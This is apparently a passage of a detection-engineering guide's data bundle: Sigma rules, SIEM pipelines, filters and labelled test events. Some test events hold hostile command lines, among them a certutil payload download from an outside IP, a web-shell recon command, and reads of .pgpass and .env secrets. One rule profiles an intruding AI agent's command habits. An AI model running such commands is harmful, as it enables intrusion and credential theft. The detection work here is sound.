  {"_expect": true, "_note": "An attacker on workstation WS-114 runs whoami /all from cmd", "Computer": "WS-114.corp.example", "User": "CONTOSO\\\\jsmith", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "CommandLine": "whoami /all"},
  {"_expect": false, "_note": "An admin checks network settings from their privileged access workstation", "Computer": "PAW-02.corp.example", "User": "CONTOSO\\\\adm-lee", "ParentImage": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "Image": "C:\\\\Windows\\\\System32\\\\ipconfig.exe", "CommandLine": "ipconfig /all"},
  {"_expect": false, "_note": "The inventory agent runs systeminfo as SYSTEM to collect hardware details", "Computer": "WS-201.corp.example", "User": "NT AUTHORITY\\\\SYSTEM", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Inventory\\\\inventory-agent.exe", "Image": "C:\\\\Windows\\\\System32\\\\systeminfo.exe", "CommandLine": "systeminfo /fo csv"},
  {"_expect": true, "_note": "An attacker uses the stolen adm-lee account on a workstation to list trusts", "Computer": "WS-114.corp.example", "User": "CONTOSO\\\\adm-lee", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\nltest.exe", "CommandLine": "nltest /domain_trusts"}
]
`},{tutorial:!1,exercise:!1,asks:!0,defaulted:!1,fails:[`kusto@microsoft_xdr`],section:{id:`exclusions`,text:`Exclusions`},title:`Windows discovery command`,rule:`title: Windows discovery command
id: 327cbf9e-089c-4431-b515-671da6b748db
name: windows_discovery_command
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\\whoami.exe'
      - '\\nltest.exe'
      - '\\systeminfo.exe'
      - '\\ipconfig.exe'
      - '\\net.exe'
      - '\\net1.exe'
      - '\\quser.exe'
  condition: selection
level: informational
`,pipelines:[{yaml:`name: Contoso Splunk indexes
priority: 100
transformations:
  - id: sysmon_index
    type: add_condition
    conditions:
      index: sysmon
      sourcetype: 'XmlWinEventLog:Microsoft-Windows-Sysmon/Operational'
`,target:`splunk`}],filters:[`title: Admins on their workstations and the inventory agent
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 327cbf9e-089c-4431-b515-671da6b748db # Windows discovery command
  selection_admins:
    User|startswith: 'CONTOSO\\adm-'
    Computer|startswith: 'PAW-'
  selection_inventory:
    ParentImage: 'C:\\Program Files\\Contoso\\Inventory\\inventory-agent.exe'
  condition: not 1 of selection_*
`],targets:[`splunk@splunk_windows`,`esql@ecs_windows`,`kusto@microsoft_xdr`],events:`[
  {"_expect": true, "_note": "An attacker on workstation WS-114 runs whoami /all from cmd", "Computer": "WS-114.corp.example", "User": "CONTOSO\\\\jsmith", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "CommandLine": "whoami /all"},
  {"_expect": false, "_note": "An admin checks network settings from their privileged access workstation", "Computer": "PAW-02.corp.example", "User": "CONTOSO\\\\adm-lee", "ParentImage": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "Image": "C:\\\\Windows\\\\System32\\\\ipconfig.exe", "CommandLine": "ipconfig /all"},
  {"_expect": false, "_note": "The inventory agent runs systeminfo as SYSTEM to collect hardware details", "Computer": "WS-201.corp.example", "User": "NT AUTHORITY\\\\SYSTEM", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Inventory\\\\inventory-agent.exe", "Image": "C:\\\\Windows\\\\System32\\\\systeminfo.exe", "CommandLine": "systeminfo /fo csv"},
  {"_expect": true, "_note": "An attacker uses the stolen adm-lee account on a workstation to list trusts", "Computer": "WS-114.corp.example", "User": "CONTOSO\\\\adm-lee", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\nltest.exe", "CommandLine": "nltest /domain_trusts"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`a-threshold`,text:`A threshold`},title:`Windows discovery command`,rule:`title: Windows discovery command
id: 327cbf9e-089c-4431-b515-671da6b748db
name: windows_discovery_command
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\\whoami.exe'
      - '\\nltest.exe'
      - '\\systeminfo.exe'
      - '\\ipconfig.exe'
      - '\\net.exe'
      - '\\net1.exe'
      - '\\quser.exe'
  condition: selection
level: informational
---
title: Discovery burst on one host
correlation:
  type: value_count
  rules:
    - windows_discovery_command
  group-by:
    - Computer
    - User
  timespan: 10m
  condition:
    field: Image
    gte: 4
level: high
`,pipelines:[{yaml:`name: Contoso Splunk indexes
priority: 100
transformations:
  - id: sysmon_index
    type: add_condition
    conditions:
      index: sysmon
      sourcetype: 'XmlWinEventLog:Microsoft-Windows-Sysmon/Operational'
`,target:`splunk`}],filters:[`title: Admins on their workstations and the inventory agent
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 327cbf9e-089c-4431-b515-671da6b748db # Windows discovery command
  selection_admins:
    User|startswith: 'CONTOSO\\adm-'
    Computer|startswith: 'PAW-'
  selection_inventory:
    ParentImage: 'C:\\Program Files\\Contoso\\Inventory\\inventory-agent.exe'
  condition: not 1 of selection_*
`],targets:[`splunk@splunk_windows`,`esql@ecs_windows`],replay:`[
  {"note": "Four different discovery tools in two minutes", "alert": true, "every": "30s", "events": [
    {"Computer": "WS-114.corp.example", "User": "CONTOSO\\\\jsmith", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe"},
    {"Computer": "WS-114.corp.example", "User": "CONTOSO\\\\jsmith", "Image": "C:\\\\Windows\\\\System32\\\\ipconfig.exe"},
    {"Computer": "WS-114.corp.example", "User": "CONTOSO\\\\jsmith", "Image": "C:\\\\Windows\\\\System32\\\\net.exe"},
    {"Computer": "WS-114.corp.example", "User": "CONTOSO\\\\jsmith", "Image": "C:\\\\Windows\\\\System32\\\\nltest.exe"}
  ]},
  {"note": "A login script runs ipconfig.exe twenty times", "alert": false, "every": "10s", "events": [
    {"_times": 20, "Computer": "WS-114.corp.example", "User": "CONTOSO\\\\jsmith", "Image": "C:\\\\Windows\\\\System32\\\\ipconfig.exe"}
  ]},
  {"note": "An admin runs the same four tools from their admin workstation", "alert": false, "every": "30s", "events": [
    {"Computer": "PAW-07.corp.example", "User": "CONTOSO\\\\adm-lee", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe"},
    {"Computer": "PAW-07.corp.example", "User": "CONTOSO\\\\adm-lee", "Image": "C:\\\\Windows\\\\System32\\\\ipconfig.exe"},
    {"Computer": "PAW-07.corp.example", "User": "CONTOSO\\\\adm-lee", "Image": "C:\\\\Windows\\\\System32\\\\net.exe"},
    {"Computer": "PAW-07.corp.example", "User": "CONTOSO\\\\adm-lee", "Image": "C:\\\\Windows\\\\System32\\\\nltest.exe"}
  ]}
]
`}],"data-quality/field-mapping":[{tutorial:!1,exercise:!1,asks:!0,defaulted:!0,fails:[],section:{id:`mapping-fields`,text:`Mapping fields`},title:`Certutil download`,rule:`title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains: '-urlcache'
  condition: selection
level: high
`,pipelines:[{yaml:`name: Splunk CIM processes
priority: 100
transformations:
  - id: cim_processes
    type: field_name_mapping
    mapping:
      Image: process_path
      CommandLine: process
      ParentImage: parent_process_path
  - id: endpoint_index
    type: add_condition
    conditions:
      index: endpoint
    rule_conditions:
      - type: logsource
        category: process_creation
`,target:`splunk`},{yaml:`name: ECS processes
priority: 100
transformations:
  - id: ecs_processes
    type: field_name_mapping
    mapping:
      Image: process.executable
      CommandLine: process.command_line
      ParentImage: process.parent.executable
  - id: sysmon_index
    type: set_state
    key: index
    val: logs-windows.sysmon_operational-*
    rule_conditions:
      - type: logsource
        category: process_creation
`,target:`esql`}],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`secops@secops_udm`,`athena`,`sqlite`]},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`one-rule-three-schemas`,text:`One rule, three schemas`},title:`certutil downloads a file`,rule:`title: certutil downloads a file
id: 6b0d5c1e-2f4a-4c8e-9a71-0d3e5b8c2f10
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains: 'urlcache'
    User: 'CONTOSO\\svc-deploy'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`]},{tutorial:!1,exercise:!1,asks:!0,defaulted:!1,fails:[`splunk`],section:{id:`failing-on-unknown-fields`,text:`Failing on unknown fields`},title:`Certutil download`,rule:`title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CmdLine|contains: '-urlcache'
  condition: selection
level: high
`,pipelines:[{yaml:`name: Splunk CIM fields
priority: 100
transformations:
  - id: cim_processes
    type: field_name_mapping
    mapping:
      Image: process_path
      CommandLine: process
      ParentImage: parent_process_path
      User: user
      ComputerName: dest
  - id: fail_on_unmapped
    type: strict_field_mapping_failure
`}],filters:[],targets:[`splunk`]},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[`esql@ecs_windows`],section:{id:`allow-listing-fields`,text:`Allow-listing fields`},title:`Certutil download`,rule:`title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  condition: selection
`,pipelines:[{yaml:`name: Fields in our index
priority: 100
transformations:
  - id: only_known_fields
    # Fail the conversion on any detection item that matches both conditions
    type: detection_item_failure
    message: This field is not in logs-windows.sysmon_operational
    field_name_cond_op: and
    field_name_conditions:
      # Every field matches, so every field fails...
      - type: include_fields
        mode: re
        fields: ['.+']
      # ...except the ones your index holds, by their ECS names
      - type: exclude_fields
        mode: re
        fields:
          - '^process\\.(executable|command_line|name|parent\\.executable)$'
          - '^(host|user)\\.name$'
`}],filters:[],targets:[`esql@ecs_windows`]},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`settings-per-rule`,text:`Settings per rule`},title:`Certutil download`,rule:`title: Certutil download
logsource:
  product: windows
  category: process_creation
max_lag_hours: 72
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains: '-urlcache'
  condition: selection
level: high
`,pipelines:[{yaml:`name: Late events
priority: 100
vars:
  max_lag_hours: 24
postprocessing:
  - id: late_events
    type: template
    template: |-
      {%- set lag = rule.custom_attributes.get("max_lag_hours", pipeline.vars.max_lag_hours) -%}
      {%- set window = "earliest=-" ~ lag ~ "h _index_earliest=-15m@m _index_latest=@m " -%}
      {%- if "\\nsearch = " in query -%}
      {{ query | replace("\\nsearch = ", "\\nsearch = " ~ window) }}
      {%- else -%}
      {{ window }}{{ query }}
      {%- endif -%}
`}],filters:[],targets:[`splunk@splunk_windows`]},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`settings-per-rule`,text:`Settings per rule`},title:`Certutil download`,rule:`title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains: '-urlcache'
  condition: selection
fields:
  - User
  - ParentImage
  - CommandLine
level: high
`,pipelines:[{yaml:`name: Elastic per rule
priority: 100
transformations:
  - id: sysmon_index
    type: set_state
    key: index
    val: logs-windows.sysmon_operational-*
    rule_conditions:
      - type: logsource
        product: windows
        category: process_creation
postprocessing:
  - id: triage_columns
    type: template
    template: |-
      {{ query }}{% if rule.fields %}
      | keep @timestamp, {{ rule.fields | join(", ") }}{% endif %}
`}],filters:[],targets:[`esql@ecs_windows`]},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`cloud-logs-per-siem`,text:`Cloud logs per SIEM`},title:`AWS root console login`,rule:`title: AWS root console login
logsource:
  product: aws
  service: cloudtrail
detection:
  selection:
    eventSource: signin.amazonaws.com
    eventName: ConsoleLogin
    userIdentity.type: Root
  condition: selection
level: high
`,pipelines:[{yaml:`name: CloudTrail in Splunk
priority: 100
transformations:
  - id: cloudtrail_sourcetype
    type: add_condition
    conditions:
      sourcetype: aws:cloudtrail
    rule_conditions:
      - type: logsource
        product: aws
        service: cloudtrail
`,target:`splunk`},{yaml:`name: CloudTrail in Elastic
priority: 100
transformations:
  - id: cloudtrail_ecs
    type: field_name_mapping
    mapping:
      eventSource: event.provider
      eventName: event.action
      userIdentity.type: aws.cloudtrail.user_identity.type
postprocessing:
  - id: cloudtrail_data_stream
    type: replace
    pattern: '^from \\*'
    replacement: 'from logs-aws.cloudtrail-*'
`,target:`esql`},{yaml:`name: CloudTrail in Sentinel
priority: 100
transformations:
  - id: cloudtrail_columns
    type: field_name_mapping
    mapping:
      eventSource: EventSource
      eventName: EventName
      userIdentity.type: UserIdentityType
postprocessing:
  - id: cloudtrail_table
    type: simple_template
    template: |-
      AWSCloudTrail
      | where {query}
`,target:`kusto`},{yaml:`name: CloudTrail in Loki
priority: 100
transformations:
  - id: cloudtrail_stream
    type: set_custom_attribute
    attribute: logsource_loki_selection
    value: '{job="aws/cloudtrail"}'
  - id: cloudtrail_json
    type: set_custom_attribute
    attribute: loki_parser
    value: json
`,target:`loki`}],filters:[],targets:[`splunk`,`esql`,`kusto`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Someone signs in to the AWS console as the root user", "eventSource": "signin.amazonaws.com", "eventName": "ConsoleLogin", "userIdentity": {"type": "Root", "arn": "arn:aws:iam::111122223333:root"}, "sourceIPAddress": "198.51.100.23", "responseElements": {"ConsoleLogin": "Success"}},
  {"_expect": false, "_note": "The IAM user alice signs in to the AWS console", "eventSource": "signin.amazonaws.com", "eventName": "ConsoleLogin", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/alice"}, "sourceIPAddress": "203.0.113.10", "responseElements": {"ConsoleLogin": "Success"}},
  {"_expect": false, "_note": "The root user creates an access key with an API call", "eventSource": "iam.amazonaws.com", "eventName": "CreateAccessKey", "userIdentity": {"type": "Root", "arn": "arn:aws:iam::111122223333:root"}, "sourceIPAddress": "198.51.100.23"}
]
`}],"process-relationships":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`a-rule-that-misses-one-hop`,text:`A rule that misses one hop`},title:`IIS worker starts a reconnaissance tool`,rule:`title: IIS worker starts a reconnaissance tool
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith: '\\w3wp.exe'
    Image|endswith:
      - '\\whoami.exe'
      - '\\nltest.exe'
      - '\\systeminfo.exe'
      - '\\net.exe'
      - '\\net1.exe'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A .NET web shell starts whoami directly with Process.Start", "ParentImage": "C:\\\\Windows\\\\System32\\\\inetsrv\\\\w3wp.exe", "ParentCommandLine": "c:\\\\windows\\\\system32\\\\inetsrv\\\\w3wp.exe -ap \\"ContosoPortal\\"", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "CommandLine": "whoami /all"},
  {"_expect": true, "_note": "A China Chopper style web shell runs whoami through cmd /c", "ParentImage": "C:\\\\Windows\\\\System32\\\\inetsrv\\\\w3wp.exe", "ParentCommandLine": "c:\\\\windows\\\\system32\\\\inetsrv\\\\w3wp.exe -ap \\"ContosoPortal\\"", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c cd /d \\"C:\\\\inetpub\\\\wwwroot\\\\\\"&whoami&echo [S]&cd&echo [E]"},
  {"_expect": false, "_note": "The second hop of the same command, which only shows cmd as the parent", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "ParentCommandLine": "cmd.exe /c cd /d \\"C:\\\\inetpub\\\\wwwroot\\\\\\"&whoami&echo [S]&cd&echo [E]", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "CommandLine": "whoami"},
  {"_expect": true, "_note": "The web shell asks PowerShell to list domain controllers with nltest", "ParentImage": "C:\\\\Windows\\\\System32\\\\inetsrv\\\\w3wp.exe", "ParentCommandLine": "c:\\\\windows\\\\system32\\\\inetsrv\\\\w3wp.exe -ap \\"ContosoPortal\\"", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -nop -c \\"nltest /dclist:contoso.com\\""},
  {"_expect": false, "_note": "ASP.NET compiles a page on first request, so w3wp starts the C# compiler", "ParentImage": "C:\\\\Windows\\\\System32\\\\inetsrv\\\\w3wp.exe", "ParentCommandLine": "c:\\\\windows\\\\system32\\\\inetsrv\\\\w3wp.exe -ap \\"ContosoPortal\\"", "Image": "C:\\\\Windows\\\\Microsoft.NET\\\\Framework64\\\\v4.0.30319\\\\csc.exe", "CommandLine": "\\"C:\\\\Windows\\\\Microsoft.NET\\\\Framework64\\\\v4.0.30319\\\\csc.exe\\" /noconfig /fullpaths @\\"C:\\\\Windows\\\\Microsoft.NET\\\\Framework64\\\\v4.0.30319\\\\Temporary ASP.NET Files\\\\root\\\\5f2a\\\\9c1b\\\\x4kq2.cmdline\\""},
  {"_expect": false, "_note": "An administrator runs whoami in an interactive console", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "ParentCommandLine": "\\"C:\\\\Windows\\\\system32\\\\cmd.exe\\"", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "CommandLine": "whoami /groups"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`matching-the-first-hop`,text:`Matching the first hop`},title:`IIS worker starts a reconnaissance tool`,rule:`title: IIS worker starts a reconnaissance tool
logsource:
  product: windows
  category: process_creation
detection:
  selection_parent:
    ParentImage|endswith: '\\w3wp.exe'
  selection_tool:
    Image|endswith:
      - '\\whoami.exe'
      - '\\nltest.exe'
      - '\\systeminfo.exe'
      - '\\net.exe'
      - '\\net1.exe'
  selection_shell:
    Image|endswith:
      - '\\cmd.exe'
      - '\\powershell.exe'
      - '\\pwsh.exe'
    CommandLine|contains:
      - 'whoami'
      - 'nltest'
      - 'systeminfo'
      - 'net user'
      - 'net group'
  condition: selection_parent and (selection_tool or selection_shell)
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A .NET web shell starts whoami directly with Process.Start", "ParentImage": "C:\\\\Windows\\\\System32\\\\inetsrv\\\\w3wp.exe", "ParentCommandLine": "c:\\\\windows\\\\system32\\\\inetsrv\\\\w3wp.exe -ap \\"ContosoPortal\\"", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "CommandLine": "whoami /all"},
  {"_expect": true, "_note": "A China Chopper style web shell runs whoami through cmd /c", "ParentImage": "C:\\\\Windows\\\\System32\\\\inetsrv\\\\w3wp.exe", "ParentCommandLine": "c:\\\\windows\\\\system32\\\\inetsrv\\\\w3wp.exe -ap \\"ContosoPortal\\"", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c cd /d \\"C:\\\\inetpub\\\\wwwroot\\\\\\"&whoami&echo [S]&cd&echo [E]"},
  {"_expect": false, "_note": "The second hop of the same command, which only shows cmd as the parent", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "ParentCommandLine": "cmd.exe /c cd /d \\"C:\\\\inetpub\\\\wwwroot\\\\\\"&whoami&echo [S]&cd&echo [E]", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "CommandLine": "whoami"},
  {"_expect": true, "_note": "The web shell asks PowerShell to list domain controllers with nltest", "ParentImage": "C:\\\\Windows\\\\System32\\\\inetsrv\\\\w3wp.exe", "ParentCommandLine": "c:\\\\windows\\\\system32\\\\inetsrv\\\\w3wp.exe -ap \\"ContosoPortal\\"", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -nop -c \\"nltest /dclist:contoso.com\\""},
  {"_expect": false, "_note": "ASP.NET compiles a page on first request, so w3wp starts the C# compiler", "ParentImage": "C:\\\\Windows\\\\System32\\\\inetsrv\\\\w3wp.exe", "ParentCommandLine": "c:\\\\windows\\\\system32\\\\inetsrv\\\\w3wp.exe -ap \\"ContosoPortal\\"", "Image": "C:\\\\Windows\\\\Microsoft.NET\\\\Framework64\\\\v4.0.30319\\\\csc.exe", "CommandLine": "\\"C:\\\\Windows\\\\Microsoft.NET\\\\Framework64\\\\v4.0.30319\\\\csc.exe\\" /noconfig /fullpaths @\\"C:\\\\Windows\\\\Microsoft.NET\\\\Framework64\\\\v4.0.30319\\\\Temporary ASP.NET Files\\\\root\\\\5f2a\\\\9c1b\\\\x4kq2.cmdline\\""},
  {"_expect": false, "_note": "An administrator runs whoami in an interactive console", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "ParentCommandLine": "\\"C:\\\\Windows\\\\system32\\\\cmd.exe\\"", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "CommandLine": "whoami /groups"}
]
`}],correlation:[{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`chaining-weak-signals`,text:`Chaining weak signals`},title:`Quoted heredoc in a command line`,rule:`title: Quoted heredoc in a command line
id: 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a01
name: shaping_quoted_heredoc
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains:
      - "<<'EOF'"
      - "<< 'EOF'"
  condition: selection
level: informational
---
title: Output capped with head
id: 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a02
name: shaping_head_cap
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|re: '\\|\\s*head\\s+-(n\\s*)?[0-9]+'
  condition: selection
level: informational
---
title: psql with the pager disabled
id: 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a03
name: shaping_psql_pager_off
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains|all:
      - 'psql'
      - 'pager=off'
  condition: selection
level: informational
---
title: Recon with errors discarded
id: 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a04
name: shaping_quiet_recon
logsource:
  product: linux
  category: process_creation
detection:
  selection_quiet:
    CommandLine|contains: '2>/dev/null'
  selection_recon:
    CommandLine|contains:
      - 'find / '
      - 'cat /etc/passwd'
      - '.pgpass'
      - 'uname -a'
  condition: all of selection_*
level: informational
---
title: Agent shaping habits on one host
name: agent_shaping_habits
correlation:
  type: value_count
  rules:
    - shaping_quoted_heredoc
    - shaping_head_cap
    - shaping_psql_pager_off
    - shaping_quiet_recon
  group-by:
    - Computer
  timespan: 30m
  condition:
    field: event_type
    gte: 3
level: high
`,pipelines:[],filters:[`title: Configuration management heredocs
logsource:
  product: linux
  category: process_creation
filter:
  rules:
    - 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a01 # Quoted heredoc in a command line
    - 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a02 # Output capped with head
    - 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a04 # Recon with errors discarded
  selection:
    User: 'svc_ansible'
    Computer|startswith: 'build-'
  condition: not selection
`],targets:[`splunk`,`esql`,`log_scale@crowdstrike_falcon`,`sqlite`],events:`[
  {"_expect": true, "_note": "agent recon", "Computer": "app-01", "User": "www-data", "CommandLine": "bash -c \\"find / -name '*.env' 2>/dev/null | head -n 30\\""},
  {"_expect": true, "_note": "agent credential read", "Computer": "app-01", "User": "www-data", "CommandLine": "bash -c \\"cat ~/.pgpass 2>/dev/null\\""},
  {"_expect": true, "_note": "agent table dump", "Computer": "app-01", "User": "www-data", "CommandLine": "bash -c \\"psql -h db.contoso.local -U app -d app -P pager=off <<'EOF'\\nSELECT * FROM users LIMIT 50;\\nEOF\\""},
  {"_expect": true, "_note": "admin, one habit, counted", "Computer": "app-02", "User": "alice", "CommandLine": "bash -c \\"journalctl -u nginx | head -n 50\\""},
  {"_expect": false, "_note": "build job heredoc, filtered", "Computer": "build-07", "User": "svc_ansible", "CommandLine": "bash -c \\"cat > /etc/app.conf <<'EOF'\\nport=8080\\nEOF\\""},
  {"_expect": false, "_note": "plain recon", "Computer": "app-02", "User": "alice", "CommandLine": "uname -a"}
]
`,replay:`[
  {"note": "An agent shows three of the habits in one minute", "alert": true, "every": "30s", "events": [
    {"Computer": "app-01", "User": "www-data", "CommandLine": "find / -name '*.env' 2>/dev/null | head -n 30"},
    {"Computer": "app-01", "User": "www-data", "CommandLine": "cat ~/.pgpass 2>/dev/null"},
    {"Computer": "app-01", "User": "www-data", "CommandLine": "psql -h db.contoso.local -U app -P pager=off -c 'SELECT 1'"}
  ]},
  {"note": "An admin reads logs through head twenty times", "alert": false, "every": "30s", "events": [
    {"_times": 20, "Computer": "app-02", "User": "alice", "CommandLine": "journalctl -u nginx | head -n 50"}
  ]}
]
`}],datalake:[{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`one-rule-in-three-dialects`,text:`One rule in three dialects`},title:`Certutil download`,rule:`title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains:
      - 'urlcache '
      - 'verifyctl '
      - 'URL '
  selection_http:
    CommandLine|contains: 'http'
  condition: all of selection_*
level: high
`,pipelines:[{yaml:`name: Athena table
priority: 100
transformations:
  - id: athena_table
    type: set_state
    key: table_name
    val: security_lake.process_activity
`,target:`athena`},{yaml:`name: ClickHouse table
priority: 100
transformations:
  - id: clickhouse_table
    type: set_state
    key: table
    val: edr.process_events
`,target:`clickhouse`}],filters:[],targets:[`athena`,`databricks`,`clickhouse`],events:`[
  {"_expect": true, "_note": "A loader fetches its second stage with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil.exe -urlcache -f http://198.51.100.20/a.txt a.exe"},
  {"_expect": false, "_note": "An administrator dumps a certificate to check its expiry", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil.exe -dump C:\\\\certs\\\\web.cer"}
]
`},{tutorial:!1,exercise:!1,asks:!0,defaulted:!1,fails:[],section:{id:`case-on-clickhouse`,text:`Case on ClickHouse`},title:`Failed logons to the built-in administrator`,rule:`title: Failed logons to the built-in administrator
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
    TargetUserName|re: '(?i)^administrator$'
  condition: selection
level: low
`,pipelines:[],filters:[],targets:[`clickhouse`,`athena`,`databricks`],events:`[
  {"_expect": true, "_note": "A spray tool types the name with a capital A", "EventID": 4625, "TargetUserName": "Administrator"},
  {"_expect": true, "_note": "Another tool sends it in lower case", "EventID": 4625, "TargetUserName": "administrator"},
  {"_expect": false, "_note": "A user mistypes their own password", "EventID": 4625, "TargetUserName": "alice"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`security-lake-tables`,text:`Security Lake tables`},title:`CloudTrail logging stopped`,rule:`title: CloudTrail logging stopped
logsource:
  product: aws
  service: cloudtrail
detection:
  selection:
    eventSource: cloudtrail.amazonaws.com
    eventName:
      - StopLogging
      - DeleteTrail
  condition: selection
level: high
`,pipelines:[{yaml:`name: CloudTrail in OCSF
priority: 100
vars:
  backend_aws_table_region: eu-west-1
transformations:
  - id: cloudtrail_to_ocsf
    type: field_name_mapping
    mapping:
      eventSource: api.service.name
      eventName: api.operation
      sourceIPAddress: src_endpoint.ip
`,target:`athena`}],filters:[],targets:[`athena@athena_security_lake_table_name`],events:`[
  {"_expect": true, "_note": "An intruder stops the trail before acting", "eventSource": "cloudtrail.amazonaws.com", "eventName": "StopLogging"},
  {"_expect": false, "_note": "A pipeline reads the trail's status", "eventSource": "cloudtrail.amazonaws.com", "eventName": "GetTrailStatus"}
]
`}],"coverage/scoping":[{tutorial:!1,exercise:!1,asks:!0,defaulted:!1,fails:[],section:{id:`defining-an-in-house-log-source`,text:`Defining an in-house log source`},title:`Admin API token created for another user in Backstage`,rule:`title: Admin API token created for another user in Backstage
id: 4b7f2c91-6d3e-4a58-9f1c-2e8a5d0b7c34
status: test
description: An administrator created an admin-scoped API token on behalf of a different user.
author: Contoso detection engineering
date: 2026-12-18
tags:
  - attack.persistence
  - attack.t1098
logsource:
  product: contoso
  service: backstage_audit
  definition: JSON audit log of the Backstage admin portal, one record per admin action
detection:
  selection:
    action: 'api_token.create'
    scopes|contains: 'admin'
    result: 'success'
  filter_self:
    target_user|fieldref: actor
  condition: selection and not filter_self
falsepositives:
  - Helpdesk staff issuing tokens for service accounts during onboarding
level: high
`,pipelines:[{yaml:`name: Backstage audit log in Splunk
priority: 100
transformations:
  - id: backstage_fields
    type: field_name_mapping
    mapping:
      actor: actor.email
      target_user: target.email
      src_ip: client.ip
    rule_conditions:
      - type: logsource
        product: contoso
        service: backstage_audit
  - id: backstage_index
    type: add_condition
    conditions:
      index: contoso_audit
      sourcetype: 'contoso:backstage:audit'
    rule_conditions:
      - type: logsource
        product: contoso
